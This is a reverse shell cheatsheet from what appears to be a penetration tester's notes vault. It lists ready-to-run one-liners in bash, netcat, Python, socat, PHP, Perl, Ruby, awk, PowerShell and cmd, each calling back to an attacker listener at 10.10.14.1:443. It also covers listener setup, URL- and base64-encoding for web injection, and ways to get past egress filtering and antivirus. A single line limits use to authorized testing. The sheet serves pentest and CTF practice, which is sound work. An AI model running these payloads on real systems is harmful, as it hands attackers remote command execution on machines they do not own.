# 🐉 Reverse Shell Cheatsheet — One-Liners for Every Language
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ SHELLS_HUB]]  ·  [[🔄 00_Shell_Workflow]]

> [!TLDR]
> **WHEN:** You have command execution (RCE, injection, a cron, a service) and need a callback **now**. Grab the line that matches what's installed on the target.
> **FLOW:** START LISTENER → FIRE ONE-LINER → CATCH → [[🔧 02_TTY_Upgrade]]
> **PRIMARY CHECKS:** listener up (`nc -lvnp`) → pick interpreter the target actually has → URL-encode if it goes through a web param
> **GOAL:** Fastest reliable path from "I can run one command" to "I have a shell".

> [!CAUTION] Set `LHOST`/`LPORT` first
> Everywhere below: `10.10.14.1` = **you**, `443` = your listener. Use **443/80** — they sail through egress filters far more often than 4444.

---

# 🎣 01 — START THE LISTENER (do this first)
```bash
rlwrap nc -lvnp 443                                   # best plain catcher (arrows/history via rlwrap)
# fully-interactive from the start (pairs with the socat payload):
socat file:`tty`,raw,echo=0 tcp-listen:443
# pwncat-cs 443        # auto-stabilizes + upload/download (if installed)
```

---

# 🐧 02 — LINUX ONE-LINERS

> [!CHECK] Pick by "what's on the box?"
> `which bash python3 python perl nc socat php ruby` — use the first that exists. Bash `/dev/tcp` needs **bash**, not `sh`.

### Bash
```bash
bash -i >& /dev/tcp/10.10.14.1/443 0>&1
# if invoked via sh, force bash:
bash -c 'bash -i >& /dev/tcp/10.10.14.1/443 0>&1'
# no /dev/tcp? use the FD 5 trick:
0<&196;exec 196<>/dev/tcp/10.10.14.1/443; sh <&196 >&196 2>&196
```

### Netcat
```bash
nc -e /bin/bash 10.10.14.1 443                        # if -e is compiled in
nc -c bash 10.10.14.1 443                             # OpenBSD variant
# no -e (most modern nc): named-pipe backpipe
rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc 10.10.14.1 443 >/tmp/f
```

### Python
```bash
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("10.10.14.1",443));[os.dup2(s.fileno(),f) for f in(0,1,2)];import pty;pty.spawn("/bin/bash")'
```

### Socat (upgraded TTY immediately)
```bash
socat TCP:10.10.14.1:443 EXEC:'/bin/bash',pty,stderr,setsid,sigint,sane
```

### PHP / Perl / Ruby
```bash
php -r '$s=fsockopen("10.10.14.1",443);exec("/bin/bash -i <&3 >&3 2>&3");'
perl -e 'use Socket;$i="10.10.14.1";$p=443;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/bash -i");};'
ruby -rsocket -e 'exit if fork;c=TCPSocket.new("10.10.14.1",443);loop{c.write(%x(#{c.gets}))}'
```

### awk (when almost nothing else exists)
```bash
awk 'BEGIN{s="/inet/tcp/0/10.10.14.1/443";while(42){do{printf"shell> "|&s;s|&getline c;if(c){while((c|&getline)>0)print $0|&s;close(c)}}while(c!="exit")close(s)}}' /dev/null
```

---

# 🪟 03 — WINDOWS ONE-LINERS  → deeper: [[🪟 04_Windows_Shells]]
```powershell
# PowerShell (the workhorse) — one line
powershell -nop -c "$c=New-Object Net.Sockets.TCPClient('10.10.14.1',443);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1|Out-String);$sb2=$sb+'PS '+(pwd).Path+'> ';$sr=([Text.Encoding]::ASCII).GetBytes($sb2);$s.Write($sr,0,$sr.Length);$s.Flush()}"
```
```cmd
nc.exe -e cmd.exe 10.10.14.1 443              :: if you can drop nc.exe
```

> [!WARNING] Through a web parameter? Encode it.
> Spaces, `&`, `|`, `>`, `;` break URLs and shells. **URL-encode** the whole payload (Burp → Ctrl+U). For double-encoding filters, encode twice. For Windows in a web context, base64 the PowerShell and run `-enc`:
> ```bash
> echo -n 'IEX(...)' | iconv -t UTF-16LE | base64 -w0     # → powershell -enc <blob>
> ```

---

# 🧭 04 — "IT WON'T CONNECT" TRIAGE
> [!FAILURE] Work the list before changing payloads
> | Symptom | Likely cause | Fix |
> | :--- | :--- | :--- |
> | Listener silent | egress filtered | switch `LPORT` → **443/80/53** |
> | Connects, dies instantly | `sh` not `bash`, or bad chars | wrap in `bash -c`, URL-encode |
> | No interpreter found | minimal box | fall back: nc backpipe → awk → `/dev/tcp` |
> | Connects, no prompt / frozen | dumb shell | upgrade → [[🔧 02_TTY_Upgrade]] |
> | Windows AV eats it | signature | base64 `-enc`, or Nishang/ConPty → [[🪟 04_Windows_Shells]] |

> [!hubris] ⚖️ Scope
> Fire these only at systems you're authorized to test. A reverse shell is an outbound C2 channel — in a real engagement, mind the noise and the destination port.

---

## 🔗 Related
- 🔧 Make it usable → [[🔧 02_TTY_Upgrade]]  ·  🪟 Windows depth → [[🪟 04_Windows_Shells]]
- 🧱 Payload factory (msfvenom) & BOF → [[🔄 00_Shell_Workflow]]  ·  🕸️ Drop a web shell → [[🕸️ 03_Web_Shells]]
- 📤 Get the binary over → [[🗂️ FT_HUB]]

> [!INFO] 🗂️ Navigation
> 🏛️ [[🏛️ HOME]] · [[🗂️ SHELLS_HUB]] · [[🔄 00_Shell_Workflow]]
